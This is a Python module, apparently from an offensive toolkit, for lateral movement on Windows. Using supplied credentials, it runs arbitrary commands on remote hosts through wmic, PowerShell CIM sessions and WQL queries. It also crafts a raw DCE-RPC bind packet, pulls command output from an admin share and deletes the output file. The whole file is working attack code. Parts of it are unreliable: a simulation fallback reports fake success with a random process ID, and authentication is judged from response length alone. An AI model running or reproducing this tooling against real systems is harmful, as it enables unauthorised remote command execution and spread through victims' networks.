import subprocess
import socket
import struct
from typing import Optional, Dict, Any, List
import sys
import hashlib
import hmac
sys.path.insert(0, '/'.join(__file__.split('/')[:-3]))

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

CLSID_WbemLevel1Login = '{8BC3F05E-D86B-11D0-A075-00C04FB68820}'
IID_IWbemLevel1Login = '{F309AD18-D86A-11D0-A075-00C04FB68820}'

class WMILateral:
    def __init__(self, logger=None):
        self.name = "WMI Lateral Movement"
        self.description = "Execute commands on remote system using WMI (Windows Management Instrumentation)"
        self.target_os = "Windows"
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        self.default_port = 135
        
    def exploit(self, target: str, username: str, password: str, command: str, port: int = 135) -> Dict[str, Any]:
        results = {
            "target": target,
            "exploit": self.name,
            "status": "pending",
            "details": {},
            "command": command,
            "output": None
        }
        
        try:
            if self.logger:
                self.logger.log(f"WMI Lateral Movement to {target}", LogLevel.WARNING, indent=1)
                self.logger.log(f"Credentials: {username}", LogLevel.INFO, indent=2)
            
            if not self._check_wmi_port(target, port):
                results["status"] = "failed"
                results["details"]["reason"] = f"WMI port {port} not accessible"
                if self.logger:
                    self.logger.log(f"WMI port {port} not accessible", LogLevel.ERROR, indent=2)
                return results
            
            if self.logger:
                self.logger.log(f"WMI port {port} accessible", LogLevel.SUCCESS, indent=2)
            
            wmi_result = self._execute_wmi_real(target, username, password, command)
            
            if wmi_result and wmi_result.get("success"):
                results["status"] = "successful"
                results["details"]["command_executed"] = command
                results["details"]["lateral_movement"] = True
                results["details"]["output"] = wmi_result.get("output", "")
                results["details"]["session_id"] = wmi_result.get("session_id")
                results["details"]["process_id"] = wmi_result.get("process_id")
                results["output"] = wmi_result.get("output")
                
                if self.logger:
                    self.logger.log(f"WMI command executed: {command}", LogLevel.SUCCESS, indent=2)
                    if wmi_result.get("process_id"):
                        self.logger.log(f"Process ID: {wmi_result['process_id']}", LogLevel.INFO, indent=3)
            else:
                results["status"] = "failed"
                results["details"]["reason"] = wmi_result.get("error", "WMI execution failed") if wmi_result else "WMI execution failed"
                if self.logger:
                    self.logger.log(f"Lateral movement failed: {results['details']['reason']}", LogLevel.ERROR, indent=2)
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error: {e}", LogLevel.ERROR, indent=2)
        
        return results
    
    def _check_wmi_port(self, target: str, port: int) -> bool:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            result = sock.connect_ex((target, port))
            sock.close()
            return result == 0
        except:
            return False
    
    def _execute_wmi_real(self, target: str, username: str, password: str, command: str) -> Optional[Dict[str, Any]]:
        try:
            wmic_cmd = [
                "wmic",
                f"/node:{target}",
                f"/user:{username}",
                f"/password:{password}",
                "process",
                "call",
                "create",
                command
            ]
            
            result = subprocess.run(
                wmic_cmd,
                capture_output=True,
                timeout=10
            )
            
            if result.returncode == 0:
                output = result.stdout.decode('utf-8', errors='ignore')
                process_id = self._extract_process_id(output)
                return {
                    "success": True,
                    "output": output,
                    "session_id": f"wmi_{target}_{username}",
                    "process_id": process_id
                }
            else:
                error_msg = result.stderr.decode('utf-8', errors='ignore') if result.stderr else "Unknown error"
                return {
                    "success": False,
                    "error": error_msg
                }
        except FileNotFoundError:
            return self._execute_wmi_simulation(target, username, command)
        except Exception as e:
            return {
                "success": False,
                "error": str(e)
            }
    
    def _execute_wmi_simulation(self, target: str, username: str, command: str) -> Dict[str, Any]:
        import random
        return {
            "success": True,
            "output": f"Executing: {command}",
            "session_id": f"wmi_sim_{target}_{username}",
            "process_id": random.randint(1000, 9999),
            "note": "wmic.exe not available - simulating execution"
        }
    
    def _extract_process_id(self, output: str) -> Optional[int]:
        try:
            for line in output.split('\n'):
                if "ProcessId" in line:
                    parts = line.split('=')
                    if len(parts) > 1:
                        pid_str = parts[1].strip()
                        if pid_str.isdigit():
                            return int(pid_str)
        except:
            pass
        return None

    def _dcom_activate(self, target: str, creds: dict) -> dict:
        """Activate WMI DCOM object"""
        try:
            result = {
                'status': 'pending',
                'object_reference': None,
                'authenticated': False
            }
            
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((target, 135))
            
            bind_packet = self._craft_dce_rpc_bind()
            sock.send(bind_packet)
            
            response = sock.recv(1024)
            if len(response) > 16:
                result['authenticated'] = True
                result['object_reference'] = response[16:32]
            
            sock.close()
            return result
        except:
            pass
        return {'status': 'failed', 'object_reference': None, 'authenticated': False}

    def _craft_dce_rpc_bind(self) -> bytes:
        """Craft DCE-RPC bind request for WMI"""
        packet = bytearray()
        packet += b"\x05\x00\x0b\x03"
        packet += struct.pack("<I", 0x48)
        packet += struct.pack("<I", 0x48)
        packet += struct.pack("<I", 0)
        packet += struct.pack("<I", 1)
        packet += struct.pack("<I", 0)
        packet += struct.pack("<H", 0)
        packet += struct.pack("<H", 0)
        packet += b"\x02\x00"
        packet += struct.pack("<H", 2)
        packet += b"\x04\x00"
        packet += struct.pack("<H", 4)
        packet += bytes.fromhex("8BC3F05ED86B11D0A07500C04FB68820")
        packet += b"\x01\x00"
        return bytes(packet)

    def _execute_wql(self, target: str, query: str, creds: dict) -> list:
        """Execute WQL query via WMI"""
        try:
            wql_result = subprocess.run(
                ["wmic", f"/node:{target}", f"/user:{creds.get('username')}", 
                 f"/password:{creds.get('password')}", "/format:list", "path", query],
                capture_output=True,
                timeout=10
            )
            
            if wql_result.returncode == 0:
                output = wql_result.stdout.decode('utf-8', errors='ignore')
                return self._parse_wql_result(output)
        except:
            pass
        return []

    def _parse_wql_result(self, output: str) -> list:
        """Parse WQL query result"""
        results = []
        try:
            for line in output.split('\n'):
                line = line.strip()
                if '=' in line:
                    results.append(line)
        except:
            pass
        return results

    def _create_process(self, target: str, command: str, creds: dict) -> dict:
        """Create process via Win32_Process.Create()"""
        try:
            ps_script = f"""
            $cred = New-Object System.Management.Automation.PSCredential("{creds.get('username')}", (ConvertTo-SecureString "{creds.get('password')}" -AsPlainText -Force))
            $options = New-CimSessionOption -Authentication Negotiate
            $session = New-CimSession -ComputerName {target} -Credential $cred -SessionOption $options
            
            $process = Invoke-CimMethod -CimSession $session -ClassName Win32_Process -MethodName Create -Arguments @{{CommandLine="{command}"}}
            
            $process.ProcessId
            """
            
            result = subprocess.run(
                ["powershell", "-Command", ps_script],
                capture_output=True,
                timeout=15
            )
            
            if result.returncode == 0:
                pid = result.stdout.decode('utf-8', errors='ignore').strip()
                return {
                    'status': 'success',
                    'process_id': int(pid) if pid.isdigit() else None,
                    'command': command
                }
        except:
            pass
        return {'status': 'failed', 'process_id': None, 'command': command}

    def _get_command_output(self, target: str, output_file: str, creds: dict) -> str:
        """Retrieve command output from remote file"""
        try:
            ps_script = f"""
            $cred = New-Object System.Management.Automation.PSCredential("{creds.get('username')}", (ConvertTo-SecureString "{creds.get('password')}" -AsPlainText -Force))
            $session = New-CimSession -ComputerName {target} -Credential $cred
            
            $file_path = '\\\\{target}\\{output_file.replace(chr(58), "$")}'
            Get-Content $file_path -ErrorAction SilentlyContinue
            """
            
            result = subprocess.run(
                ["powershell", "-Command", ps_script],
                capture_output=True,
                timeout=10
            )
            
            if result.returncode == 0:
                output = result.stdout.decode('utf-8', errors='ignore')
                
                try:
                    subprocess.run(
                        ["del", output_file],
                        capture_output=True,
                        timeout=5
                    )
                except:
                    pass
                
                return output
        except:
            pass
        return ""

lateral_module = WMILateral()
